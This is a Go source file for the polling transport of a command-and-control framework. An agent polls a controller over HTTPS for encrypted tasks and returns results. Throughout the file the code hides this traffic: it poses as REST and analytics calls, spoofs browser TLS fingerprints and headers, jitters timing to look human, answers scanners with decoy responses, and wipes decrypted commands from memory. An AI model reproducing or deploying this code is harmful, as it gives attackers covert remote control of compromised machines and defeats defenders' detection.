// Package polling provides an HTTPS beacon-style polling transport for
// restrictive egress environments where P2P connections are blocked.
//
// Architecture:
//   - Server runs on the controller node, listens on an HTTPS endpoint
//   - Client (agent) polls the server periodically for queued commands
//   - Responses are sent back via POST on the next poll cycle
//   - Traffic mimics standard REST API calls (JSON, normal headers)
//
// Wire format: all payloads are NaCl Secretbox encrypted using a PSK-derived
// key, then base64-encoded inside a JSON wrapper to pass through corporate
// proxies and WAFs that inspect content types.
package polling

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"math"
	"math/big"
	"net"
	"net/http"
	"net/url"
	"runtime"
	"sync"
	"time"

	"golang.org/x/crypto/nacl/secretbox"
	"internal/sync-mesh/pkg/keyderiv"
	"internal/sync-mesh/pkg/logger"
	"internal/sync-mesh/pkg/safego"
	"internal/sync-mesh/pkg/transport"
)

const (
	nonceSize = 24
	keySize   = 32
)

// defaultEndpoints is a set of plausible, generic REST/analytics paths the
// client rotates across and the server serves in parallel (blueprint IOC-R10,
// Module G). Rotating breaks the "regular POST to a single /api/v1/sync path"
// beacon signature. Operators should override these to match their cover
// domain's real API surface — a static list is itself a weak forensic marker.
var defaultEndpoints = []string{
	"/api/v1/sync",
	"/api/v1/events",
	"/api/v2/config",
	"/cdn/manifest.json",
	"/telemetry/collect",
	"/g/collect",
}

// cryptoRandN returns a crypto-random int in [0, n). Returns 0 for n<=0.
func cryptoRandN(n int) int {
	if n <= 0 {
		return 0
	}
	v, err := rand.Int(rand.Reader, big.NewInt(int64(n)))
	if err != nil {
		return 0
	}
	return int(v.Int64())
}

// cryptoRandFloat64 returns a uniform float64 in [0,1) with 53 bits of entropy
// (the IEEE-754 double mantissa width) drawn from crypto/rand — so the human
// jitter has no math/rand seed to leak or predict.
func cryptoRandFloat64() float64 {
	var buf [8]byte
	if _, err := rand.Read(buf[:]); err != nil {
		return 0
	}
	bits := binary.BigEndian.Uint64(buf[:]) >> 11 // top 53 bits
	return float64(bits) / (1 << 53)
}

// cryptoNormalSample returns a standard normal variate N(0,1) via the
// Box–Muller transform, both uniforms sourced from crypto/rand:
//
//	Z = sqrt(-2·ln(U1)) · cos(2π·U2)
func cryptoNormalSample() float64 {
	u1 := cryptoRandFloat64()
	for u1 == 0 { // guard against log(0)
		u1 = cryptoRandFloat64()
	}
	u2 := cryptoRandFloat64()
	return math.Sqrt(-2*math.Log(u1)) * math.Cos(2*math.Pi*u2)
}

// envelope encrypts/decrypts polling payloads.
type envelope struct {
	key [keySize]byte
}

func newEnvelope(psk string) *envelope {
	e := &envelope{}
	e.key = keyderiv.Key32(psk, "polling")
	return e
}

func (e *envelope) seal(plaintext []byte) ([]byte, error) {
	var nonce [nonceSize]byte
	if _, err := rand.Read(nonce[:]); err != nil {
		return nil, err
	}
	out := make([]byte, nonceSize, nonceSize+len(plaintext)+secretbox.Overhead)
	copy(out, nonce[:])
	return secretbox.Seal(out, plaintext, &nonce, &e.key), nil
}

func (e *envelope) open(data []byte) ([]byte, error) {
	if len(data) < nonceSize+secretbox.Overhead {
		return nil, fmt.Errorf("payload too short")
	}
	var nonce [nonceSize]byte
	copy(nonce[:], data[:nonceSize])
	plain, ok := secretbox.Open(nil, data[nonceSize:], &nonce, &e.key)
	if !ok {
		return nil, fmt.Errorf("decryption failed")
	}
	return plain, nil
}

// --------------------------------------------------------------------------
// Wire types — look like a generic REST API
// --------------------------------------------------------------------------

type pollRequest struct {
	ID   string `json:"id"`
	Data string `json:"data,omitempty"` // base64 encrypted response payload
}

type pollResponse struct {
	Tasks []pollTask `json:"tasks,omitempty"`
}

type pollTask struct {
	ID   string `json:"id"`
	Data string `json:"data"` // base64 encrypted command payload
}

// --------------------------------------------------------------------------
// Server (runs on controller)
// --------------------------------------------------------------------------

type ServerConfig struct {
	Addr string // listen address, e.g. ":443"
	PSK  string // pre-shared key (required)
	Cert string // TLS cert file (optional, self-signed if empty)
	Key  string // TLS key file

	// Endpoints are the request paths served (all map to the same handler).
	// Empty uses defaultEndpoints. Lets the client rotate across paths.
	Endpoints []string
	// LongPollWait, if >0, holds an empty poll open until a command is queued
	// for that agent or this deadline elapses — cutting the beacon rate and
	// mimicking long-poll/SSE APIs (blueprint IOC-R10).
	LongPollWait time.Duration
}

type Server struct {
	cfg      ServerConfig
	env      *envelope
	mu       sync.Mutex
	queues   map[string][]queuedCmd   // agentID -> pending commands
	results  map[string]chan string   // cmdID -> result channel
	notify   map[string]chan struct{} // agentID -> long-poll wakeup
	handler  func(agentID, payload string) string
	srv      *http.Server
	listener net.Listener
}

type queuedCmd struct {
	ID      string
	Payload string
}

func NewServer(cfg ServerConfig, handler func(agentID, payload string) string) *Server {
	return &Server{
		cfg:     cfg,
		env:     newEnvelope(cfg.PSK),
		queues:  make(map[string][]queuedCmd),
		results: make(map[string]chan string),
		notify:  make(map[string]chan struct{}),
		handler: handler,
	}
}

// QueueCommand enqueues a command for the given agent. Returns a channel
// that receives the result when the agent reports back.
func (s *Server) QueueCommand(agentID, cmdID, payload string) <-chan string {
	s.mu.Lock()
	defer s.mu.Unlock()

	ch := make(chan string, 1)
	s.results[cmdID] = ch
	s.queues[agentID] = append(s.queues[agentID], queuedCmd{ID: cmdID, Payload: payload})
	// Wake any long-poll waiter for this agent.
	if n, ok := s.notify[agentID]; ok {
		select {
		case n <- struct{}{}:
		default:
		}
	}
	return ch
}

// notifyChanLocked returns (creating if needed) the wakeup channel for an
// agent. Caller must hold s.mu.
func (s *Server) notifyChanLocked(agentID string) chan struct{} {
	if ch, ok := s.notify[agentID]; ok {
		return ch
	}
	ch := make(chan struct{}, 1)
	s.notify[agentID] = ch
	return ch
}

func (s *Server) endpoints() []string {
	if len(s.cfg.Endpoints) > 0 {
		return s.cfg.Endpoints
	}
	return defaultEndpoints
}

func (s *Server) Start() error {
	mux := http.NewServeMux()
	for _, ep := range s.endpoints() {
		mux.HandleFunc(ep, s.handleSync)
	}
	mux.HandleFunc("/api/v1/health", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		w.Write([]byte(`{"status":"ok"}`))
	})

	// Give write/read headroom beyond the long-poll wait so held connections
	// aren't cut off mid-wait.
	writeTimeout := 30 * time.Second
	if s.cfg.LongPollWait+15*time.Second > writeTimeout {
		writeTimeout = s.cfg.LongPollWait + 15*time.Second
	}
	s.srv = &http.Server{
		Handler:      mux,
		ReadTimeout:  30 * time.Second,
		WriteTimeout: writeTimeout,
		IdleTimeout:  120 * time.Second,
	}

	ln, err := net.Listen("tcp", s.cfg.Addr)
	if err != nil {
		return fmt.Errorf("listen: %w", err)
	}
	s.listener = ln

	if s.cfg.Cert != "" && s.cfg.Key != "" {
		cert, err := tls.LoadX509KeyPair(s.cfg.Cert, s.cfg.Key)
		if err != nil {
			ln.Close()
			return fmt.Errorf("tls: %w", err)
		}
		s.listener = tls.NewListener(ln, &tls.Config{
			Certificates: []tls.Certificate{cert},
			MinVersion:   tls.VersionTLS12,
		})
	}

	safego.GoOnce("poll-server", func() {
		if err := s.srv.Serve(s.listener); err != nil && err != http.ErrServerClosed {
			logger.Error("poll server: %v", err)
		}
	})

	logger.Info("Polling server listening on %s", s.cfg.Addr)
	return nil
}

func (s *Server) Stop() {
	if s.srv != nil {
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		s.srv.Shutdown(ctx)
	}
}

// ListenAddr returns the actual address the server is listening on (useful when port=0).
func (s *Server) ListenAddr() string {
	if s.listener != nil {
		return s.listener.Addr().String()
	}
	return s.cfg.Addr
}

func (s *Server) handleSync(w http.ResponseWriter, r *http.Request) {
	// Method-mix (blueprint IOC-R10): GET fetches tasks (agent id in query),
	// POST submits a result (and also fetches). Both are accepted so the client
	// can vary its verb the way a real REST client does.
	var req pollRequest
	switch r.Method {
	case http.MethodGet:
		req.ID = r.URL.Query().Get("id")
	case http.MethodPost, http.MethodPut:
		// POST and PUT both carry a JSON body (client verb-mix, Sprint 2.1).
		body, err := io.ReadAll(io.LimitReader(r.Body, 2<<20))
		if err != nil {
			http.Error(w, `{"error":"bad request"}`, http.StatusBadRequest)
			return
		}
		if err := json.Unmarshal(body, &req); err != nil {
			http.Error(w, `{"error":"bad request"}`, http.StatusBadRequest)
			return
		}
	default:
		http.Error(w, `{"error":"method not allowed"}`, http.StatusMethodNotAllowed)
		return
	}

	// A request with no agent id is a probe/scanner, not one of our agents (real
	// agents always send an id). Serve a realistic empty list API rather than an
	// empty task set, so the endpoint reads as an ordinary REST resource.
	if req.ID == "" {
		writeDecoyAPIResponse(w)
		return
	}

	if req.Data != "" {
		raw, err := base64.StdEncoding.DecodeString(req.Data)
		if err == nil {
			if plain, err := s.env.open(raw); err == nil {
				var result struct {
					CmdID   string `json:"cmd_id"`
					Payload string `json:"payload"`
				}
				if json.Unmarshal(plain, &result) == nil {
					s.mu.Lock()
					if ch, ok := s.results[result.CmdID]; ok {
						select {
						case ch <- result.Payload:
						default:
						}
						delete(s.results, result.CmdID)
					}
					s.mu.Unlock()
				}
			}
		}
	}

	s.mu.Lock()
	pending := s.queues[req.ID]
	s.queues[req.ID] = nil
	s.mu.Unlock()

	// Long-poll: if nothing pending, hold the connection until a command is
	// queued for this agent or the deadline elapses (blocks the empty-response
	// beacon burst). Bounded by request context so client disconnects unblock.
	if len(pending) == 0 && s.cfg.LongPollWait > 0 && req.ID != "" {
		s.mu.Lock()
		wake := s.notifyChanLocked(req.ID)
		s.mu.Unlock()
		select {
		case <-wake:
		case <-time.After(s.cfg.LongPollWait):
		case <-r.Context().Done():
			return
		}
		s.mu.Lock()
		pending = s.queues[req.ID]
		s.queues[req.ID] = nil
		s.mu.Unlock()
	}

	resp := pollResponse{}
	for _, cmd := range pending {
		plain, _ := json.Marshal(map[string]string{"cmd_id": cmd.ID, "payload": cmd.Payload})
		sealed, err := s.env.seal(plain)
		if err != nil {
			continue
		}
		resp.Tasks = append(resp.Tasks, pollTask{
			ID:   cmd.ID,
			Data: base64.StdEncoding.EncodeToString(sealed),
		})
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(resp)
}

// --------------------------------------------------------------------------
// Client (runs on agent / rascal)
// --------------------------------------------------------------------------

type ClientConfig struct {
	URL         string        // e.g. "https://cdn.example.com/api/v1/sync"
	PSK         string        // must match server PSK
	AgentID     string        // this agent's identifier (peer ID)
	MinInterval time.Duration // minimum poll interval (default 5s)
	MaxInterval time.Duration // maximum poll interval (default 30s)
	// JitterPct is an extra ±percent randomness band applied AFTER a delay is
	// drawn uniformly inside [MinInterval, MaxInterval] (evasion poll_jitter_pct,
	// rascal -poll-jitter). Unlike the fence — which is a hard clamp and thus a
	// detectable min/max in inter-beacon timing — this deviation can push the
	// effective delay outside the fence, smearing both edges. 0 disables it.
	// Range 0..100; the jittered delay is floored at 100ms.
	JitterPct int
	// ── Human-jitter shaping (blueprint Sprint 2.x) ──
	// After the fence draw + ±JitterPct smear, the delay is shaped by a LOG-NORMAL
	// human-browsing model instead of the old bi-modal idle-stretch. JitterSigma is
	// the log-normal σ (0 => default 0.6); JitterMaxMul caps the multiplier
	// (0/<1 => default 15×). Burst enables the rapid-poll burst simulator. Schedule
	// scales the cadence by local hour-of-day; a zero value gets DefaultHumanSchedule
	// so the overnight slowdown stays on.
	JitterSigma  float64
	JitterMaxMul float64
	Burst        bool
	Schedule     HumanSchedule
	ProxyURL     string // HTTP(S) proxy (optional)
	TLSSni       string // SNI for uTLS fingerprint (default: host from URL)

	// Endpoints, if set, are request paths the client rotates across (joined to
	// the origin of URL). Empty keeps single-endpoint mode using URL verbatim
	// (blueprint IOC-R10, Module G).
	Endpoints []string
	// LongPollWait matches the server's long-poll deadline. When >0 the client
	// re-polls quickly (the wait happens server-side) and lengthens its HTTP
	// timeout to accommodate held connections.
	LongPollWait time.Duration

	// ── Malleable-C2 HTTP identity (ADV-6, from evasion.NetworkConfig) ──
	// UserAgent overrides the built-in Chrome UA on every poll request. Empty
	// keeps transport.ChromeUserAgent.
	UserAgent string
	// TLSHello selects the uTLS ClientHello to mimic (chrome|firefox|safari|edge|
	// ios|randomized). Empty or unrecognized keeps the pinned Chrome hello.
	TLSHello string
	// Headers are extra/override request headers merged over the browser mimicry
	// headers (a set here wins over the hardcoded value). Empty keeps defaults.
	Headers map[string]string

	// ScrubBuffers, when set (evasion RuntimeConfig.ScrubTransientBuffers),
	// zeroes the decrypted command plaintext and the marshaled result plaintext
	// []byte buffers as soon as they are consumed, so a decrypted task/result
	// doesn't linger in a reusable heap buffer for a later memory scrape. HONEST
	// SCOPE: only the []byte buffers we own are wiped — the derived Go strings
	// (cmd.Payload, the executor's copies) are immutable and GC-managed, and a
	// prior GC may already have copied the bytes; this is a reduction of the
	// plaintext residency window, not a guarantee of zero residency.
	ScrubBuffers bool
}

// secureZero overwrites b with zeros. runtime.KeepAlive stops the compiler from
// eliding the writes as dead stores when b is about to go out of scope.
func secureZero(b []byte) {
	for i := range b {
		b[i] = 0
	}
	runtime.KeepAlive(b)
}

type Client struct {
	cfg     ClientConfig
	env     *envelope
	http    *http.Client
	origin  string // scheme://host derived from URL, for endpoint rotation
	ctx     context.Context
	cancel  context.CancelFunc
	cmdCh   chan ReceivedCommand
	resultQ []pendingResult
	human   *HumanTimer // log-normal + burst inter-poll shaper
	mu      sync.Mutex

	// nowHour returns the local hour-of-day for schedule scaling; nil uses
	// time.Now().Hour(). Tests inject a fixed hour for determinism.
	nowHour func() int

	// methodFn selects the HTTP verb for a poll; nil uses the weighted
	// pollMethod mix. Tests inject a deterministic chooser here.
	methodFn func(hasResult bool) string
}

// pickMethod returns the verb for this poll, using the injected chooser if set.
func (c *Client) pickMethod(hasResult bool) string {
	if c.methodFn != nil {
		return c.methodFn(hasResult)
	}
	return pollMethod(hasResult)
}

type ReceivedCommand struct {
	CmdID   string
	Payload string
}

type pendingResult struct {
	CmdID   string
	Payload string
}

func NewClient(cfg ClientConfig) *Client {
	// Share the fence/schedule zero-value fallbacks with UpdateTiming so a
	// launch-time config and a hot-reload default identically.
	t := TimingConfig{MinInterval: cfg.MinInterval, MaxInterval: cfg.MaxInterval, Schedule: cfg.Schedule}
	normalizeTiming(&t)
	cfg.MinInterval, cfg.MaxInterval, cfg.Schedule = t.MinInterval, t.MaxInterval, t.Schedule

	httpClient := buildHTTPClient(cfg)

	var origin string
	if u, err := url.Parse(cfg.URL); err == nil {
		origin = u.Scheme + "://" + u.Host
	}

	ctx, cancel := context.WithCancel(context.Background())
	return &Client{
		cfg:    cfg,
		env:    newEnvelope(cfg.PSK),
		http:   httpClient,
		origin: origin,
		ctx:    ctx,
		cancel: cancel,
		cmdCh:  make(chan ReceivedCommand, 64),
		human:  NewHumanTimer(cfg.JitterSigma, cfg.JitterMaxMul, cfg.Schedule, cfg.Burst),
	}
}

// pickURL selects the request URL for this poll, rotating across configured
// endpoints (blueprint IOC-R10). Single-endpoint mode returns URL unchanged.
func (c *Client) pickURL() string {
	if len(c.cfg.Endpoints) == 0 || c.origin == "" {
		return c.cfg.URL
	}
	return c.origin + c.cfg.Endpoints[cryptoRandN(len(c.cfg.Endpoints))]
}

// buildHTTPClient returns an HTTP client whose TLS fingerprint mimics Chrome
// (uTLS) with session-ticket resumption, eliminating the Go-default TLS IoC on
// the polling path (blueprint IOC-R9/R7). When an explicit proxy is configured
// the uTLS transport cannot be used, so a standard transport is used as a
// pragmatic fallback.
func buildHTTPClient(cfg ClientConfig) *http.Client {
	// Held long-poll connections need a timeout beyond the server's wait.
	timeout := 30 * time.Second
	if cfg.LongPollWait+15*time.Second > timeout {
		timeout = cfg.LongPollWait + 15*time.Second
	}

	sni := cfg.TLSSni
	if sni == "" {
		if u, err := url.Parse(cfg.URL); err == nil {
			sni = u.Hostname()
		}
	}
	rt := transport.NewUTLSRoundTripper(sni)

	// Malleable-C2 HTTP identity (ADV-6): override the pinned Chrome UA/JA3 when
	// a profile requested a different browser fingerprint. An unrecognized hello
	// name keeps the Chrome default (the evasion linter warns on the profile).
	if cfg.UserAgent != "" {
		rt.SetUserAgent(cfg.UserAgent)
	}
	if cfg.TLSHello != "" {
		if id, ok := transport.ClientHelloByName(cfg.TLSHello); ok {
			rt.SetClientHello(id)
		}
	}

	// When an egress proxy is required, tunnel through it via CONNECT while
	// keeping the end-to-end uTLS handshake to the target — the previous
	// fallback used Go-default TLS through the proxy (blueprint IOC-R9).
	if cfg.ProxyURL != "" {
		if pu, err := url.Parse(cfg.ProxyURL); err == nil {
			rt.SetProxy(pu)
		}
	}
	return rt.StdClient(timeout)
}

// Commands returns the channel of received commands from the server.
func (c *Client) Commands() <-chan ReceivedCommand {
	return c.cmdCh
}

// UpdateIdentity live-swaps the malleable-C2 HTTP identity (ADV-6 hot-reload).
// It is safe to call while the poll loop is running: fields are mutated under
// the same lock doPoll() snapshots them with. Only the User-Agent, extra
// headers, and — when it actually changes — the uTLS ClientHello are updated;
// the transport is rebuilt only on a TLSHello change (which is what alters the
// JA3/JA4), so a UA/header-only reload keeps existing connections warm. The
// poll URL/endpoints are intentionally NOT hot-reloaded here — moving the
// beacon endpoint mid-flight is a reconnect, not an identity tweak.
func (c *Client) UpdateIdentity(userAgent, tlsHello string, headers map[string]string) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.cfg.UserAgent = userAgent
	c.cfg.Headers = headers
	if tlsHello != c.cfg.TLSHello {
		c.cfg.TLSHello = tlsHello
		c.http = buildHTTPClient(c.cfg)
	}
}

// CurrentIdentity returns a snapshot of the live malleable-C2 HTTP identity
// (User-Agent, uTLS ClientHello id, extra headers), read under c.mu so it is
// safe to call while the poll loop runs. It is the read side UpdateIdentity's
// write side pairs with — a caller merges a partial change onto this snapshot
// and hands the result back to UpdateIdentity (the reident mesh-push). The
// returned headers map is a copy, so the caller may mutate it freely.
func (c *Client) CurrentIdentity() (userAgent, tlsHello string, headers map[string]string) {
	c.mu.Lock()
	defer c.mu.Unlock()
	var hdr map[string]string
	if c.cfg.Headers != nil {
		hdr = make(map[string]string, len(c.cfg.Headers))
		for k, v := range c.cfg.Headers {
			hdr[k] = v
		}
	}
	return c.cfg.UserAgent, c.cfg.TLSHello, hdr
}

// TimingConfig is the hot-reloadable subset of ClientConfig that shapes the
// inter-poll cadence: the [Min,Max] fence, the ±JitterPct smear, and the
// log-normal / schedule / burst human shaper. It is the timing counterpart to
// UpdateIdentity's HTTP-identity swap.
type TimingConfig struct {
	MinInterval  time.Duration
	MaxInterval  time.Duration
	JitterPct    int
	JitterSigma  float64
	JitterMaxMul float64
	Burst        bool
	Schedule     HumanSchedule
}

// UpdateTiming live-swaps the inter-poll timing model (the jitter fence, the
// ±JitterPct smear, and the log-normal / schedule / burst human shaper) while
// the poll loop is running (ADV-6 hot-reload, timing counterpart of
// UpdateIdentity). It mutates cfg under c.mu — the same lock nextPollDelay()
// now snapshots the timing fields with — and rebuilds the HumanTimer atomically
// under that lock, so a concurrent reload can never tear the shaper (which
// carries live burst state) out from under an in-flight nextPollDelay() draw.
// Zero/empty values fall back to the same defaults NewClient applies, so a
// partial profile can never collapse the fence to a degenerate 0..0 draw or
// silently drop the default overnight slowdown.
func (c *Client) UpdateTiming(t TimingConfig) {
	normalizeTiming(&t)
	c.mu.Lock()
	defer c.mu.Unlock()
	c.cfg.MinInterval = t.MinInterval
	c.cfg.MaxInterval = t.MaxInterval
	c.cfg.JitterPct = t.JitterPct
	c.cfg.JitterSigma = t.JitterSigma
	c.cfg.JitterMaxMul = t.JitterMaxMul
	c.cfg.Burst = t.Burst
	c.cfg.Schedule = t.Schedule
	c.human = NewHumanTimer(t.JitterSigma, t.JitterMaxMul, t.Schedule, t.Burst)
}

// CurrentTiming returns a snapshot of the live inter-poll timing config, read
// under c.mu so it is safe to call while the poll loop runs. It is the read side
// UpdateTiming's write side pairs with — a caller merges a partial change onto
// this snapshot and hands the result back to UpdateTiming (the retime mesh-push).
func (c *Client) CurrentTiming() TimingConfig {
	c.mu.Lock()
	defer c.mu.Unlock()
	return TimingConfig{
		MinInterval:  c.cfg.MinInterval,
		MaxInterval:  c.cfg.MaxInterval,
		JitterPct:    c.cfg.JitterPct,
		JitterSigma:  c.cfg.JitterSigma,
		JitterMaxMul: c.cfg.JitterMaxMul,
		Burst:        c.cfg.Burst,
		Schedule:     c.cfg.Schedule,
	}
}

// normalizeTiming applies the framework's zero-value fallbacks (5s/30s fence,
// default overnight schedule) so both NewClient and a hot-reload treat an unset
// field identically — the single source of truth for those defaults.
func normalizeTiming(t *TimingConfig) {
	if t.MinInterval == 0 {
		t.MinInterval = 5 * time.Second
	}
	if t.MaxInterval == 0 {
		t.MaxInterval = 30 * time.Second
	}
	// A zero-value schedule keeps the framework's default overnight slowdown on;
	// an operator who set even one window edge gets exactly what they configured.
	if t.Schedule == (HumanSchedule{}) {
		t.Schedule = DefaultHumanSchedule()
	}
}

// SendResult queues a command result to be sent on the next poll.
func (c *Client) SendResult(cmdID, payload string) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.resultQ = append(c.resultQ, pendingResult{CmdID: cmdID, Payload: payload})
}

// requeue puts an unsent result back at the front of the queue after a failed
// POST so a transient network error doesn't drop the command output.
func (c *Client) requeue(p *pendingResult) {
	if p == nil {
		return
	}
	c.mu.Lock()
	c.resultQ = append([]pendingResult{*p}, c.resultQ...)
	c.mu.Unlock()
}

func (c *Client) Start() {
	safego.GoOnce("poll-client", c.pollLoop)
}

func (c *Client) Stop() {
	c.cancel()
}

func (c *Client) pollLoop() {
	for {
		select {
		case <-c.ctx.Done():
			return
		case <-time.After(c.nextPollDelay()):
		}

		c.doPoll()
	}
}

// nextPollDelay produces the sleep before the next poll. With long-poll the
// server absorbs the waiting, so the client re-polls quickly with light jitter.
// Otherwise it jitters between Min/Max and occasionally injects a much longer
// idle gap — modelling a human's bursty/away pattern rather than a fixed-period
// beacon (blueprint IOC-R10).
func (c *Client) nextPollDelay() time.Duration {
	// Snapshot the (hot-reloadable) timing fields + shaper pointer under the same
	// lock UpdateTiming() mutates them with. UpdateTiming can swap c.human mid-run,
	// so the pointer read must be locked; the drawing/shaping below then runs on
	// the snapshot outside the lock (only this goroutine calls nextPollDelay, so
	// the HumanTimer's internal burst state is never touched concurrently).
	c.mu.Lock()
	longPoll := c.cfg.LongPollWait
	minI, maxI := c.cfg.MinInterval, c.cfg.MaxInterval
	jitterPct := c.cfg.JitterPct
	human := c.human
	c.mu.Unlock()

	if longPoll > 0 {
		return cryptoRandDuration(500*time.Millisecond, 2500*time.Millisecond)
	}
	base := cryptoRandDuration(minI, maxI)
	// Smear the two hard fence edges with the extra ±JitterPct band (evasion
	// poll_jitter_pct). Applied BEFORE the human shaper so the log-normal/schedule
	// shaping stacks on top; unlike the fence draw this can dip below MinInterval,
	// which is the whole point — a min/max clamp is itself a timing IOC.
	base = applyJitter(base, jitterPct)
	// Shape into a log-normal, schedule-scaled (and optionally bursty) human
	// browsing pattern (blueprint Sprint 2.x). Outside a burst this only ever
	// lengthens the delay.
	hour := time.Now().Hour()
	if c.nowHour != nil {
		hour = c.nowHour()
	}
	return human.Next(base, hour)
}

func (c *Client) doPoll() {
	// Decide the verb: POST when we have a result to submit, GET otherwise
	// (method-mix, blueprint IOC-R10).
	c.mu.Lock()
	var pending *pendingResult
	if len(c.resultQ) > 0 {
		r := c.resultQ[0]
		c.resultQ = c.resultQ[1:]
		pending = &r
	}
	// Snapshot the (hot-reloadable) HTTP identity + client under the same lock so
	// a concurrent UpdateIdentity() from a profile hot-reload (SIGHUP) can never
	// tear the transport out from under an in-flight poll.
	httpClient := c.http
	userAgent := c.cfg.UserAgent
	headers := c.cfg.Headers
	c.mu.Unlock()

	reqURL := c.pickURL()
	// Weighted verb mix (blueprint Sprint 2.1). pickMethod(true) only ever
	// returns a body-bearing verb, so a pending result is never stranded on a
	// GET that cannot carry it.
	method := c.pickMethod(pending != nil)

	var httpReq *http.Request
	var err error

	if method == http.MethodGet {
		// Bodyless fetch: agent id travels in the query. A GET never submits a
		// result, so any pending result stays queued for a later body request.
		u, perr := url.Parse(reqURL)
		if perr != nil {
			c.requeue(pending)
			return
		}
		q := u.Query()
		q.Set("id", c.cfg.AgentID)
		u.RawQuery = q.Encode()
		httpReq, err = http.NewRequestWithContext(c.ctx, method, u.String(), nil)
		if err != nil {
			c.requeue(pending)
			return
		}
	} else {
		// POST/PUT: agent id (and the optional sealed result) ride in a JSON body.
		req := pollRequest{ID: c.cfg.AgentID}
		if pending != nil {
			plain, _ := json.Marshal(map[string]string{"cmd_id": pending.CmdID, "payload": pending.Payload})
			if sealed, serr := c.env.seal(plain); serr == nil {
				req.Data = base64.StdEncoding.EncodeToString(sealed)
			}
			// Wipe the marshaled result plaintext once sealed (ScrubTransientBuffers).
			if c.cfg.ScrubBuffers {
				secureZero(plain)
			}
		}
		body, _ := json.Marshal(req)
		httpReq, err = http.NewRequestWithContext(c.ctx, method, reqURL, bytes.NewReader(body))
		if err != nil {
			c.requeue(pending)
			return
		}
		httpReq.Header.Set("Content-Type", "application/json")
	}
	applyBrowserHeaders(httpReq, userAgent, headers)

	resp, err := httpClient.Do(httpReq)
	if err != nil {
		logger.Debug("poll failed: %v", err)
		c.requeue(pending)
		return
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		c.requeue(pending)
		return
	}

	respBody, err := io.ReadAll(io.LimitReader(resp.Body, 2<<20))
	if err != nil {
		return
	}

	var pollResp pollResponse
	if err := json.Unmarshal(respBody, &pollResp); err != nil {
		return
	}

	for _, task := range pollResp.Tasks {
		raw, err := base64.StdEncoding.DecodeString(task.Data)
		if err != nil {
			continue
		}
		plain, err := c.env.open(raw)
		if err != nil {
			continue
		}
		var cmd struct {
			CmdID   string `json:"cmd_id"`
			Payload string `json:"payload"`
		}
		if json.Unmarshal(plain, &cmd) == nil {
			select {
			case c.cmdCh <- ReceivedCommand{CmdID: cmd.CmdID, Payload: cmd.Payload}:
			default:
			}
		}
		// Wipe the decrypted-command plaintext + its base64-decoded ciphertext
		// buffer once consumed (ScrubTransientBuffers). cmd.Payload is a Go string
		// copy we cannot zero — see the ScrubBuffers doc for that honest limit.
		if c.cfg.ScrubBuffers {
			secureZero(plain)
			secureZero(raw)
		}
	}
}

func cryptoRandDuration(min, max time.Duration) time.Duration {
	diff := max - min
	if diff <= 0 {
		return min
	}
	n, err := rand.Int(rand.Reader, big.NewInt(int64(diff)))
	if err != nil {
		return min
	}
	return min + time.Duration(n.Int64())
}

// applyJitter nudges d by a crypto-random ±pct percent. The result can fall
// OUTSIDE the [min,max] fence it was drawn from — that is deliberate: it smears
// the two hard fence edges into a soft distribution so the min/max clamp is not
// itself an inter-beacon timing IOC. pct<=0 (or d<=0) returns d unchanged; the
// jittered delay is floored at 100ms so jitter can never collapse to a hot loop.
func applyJitter(d time.Duration, pct int) time.Duration {
	if pct <= 0 || d <= 0 {
		return d
	}
	if pct > 100 {
		pct = 100
	}
	span := int64(d) * int64(pct) / 100 // max absolute deviation, ns
	if span <= 0 {
		return d
	}
	offset := int64(cryptoRandN(int(2*span+1))) - span // uniform in [-span, +span]
	out := d + time.Duration(offset)
	if out < 100*time.Millisecond {
		out = 100 * time.Millisecond
	}
	return out
}
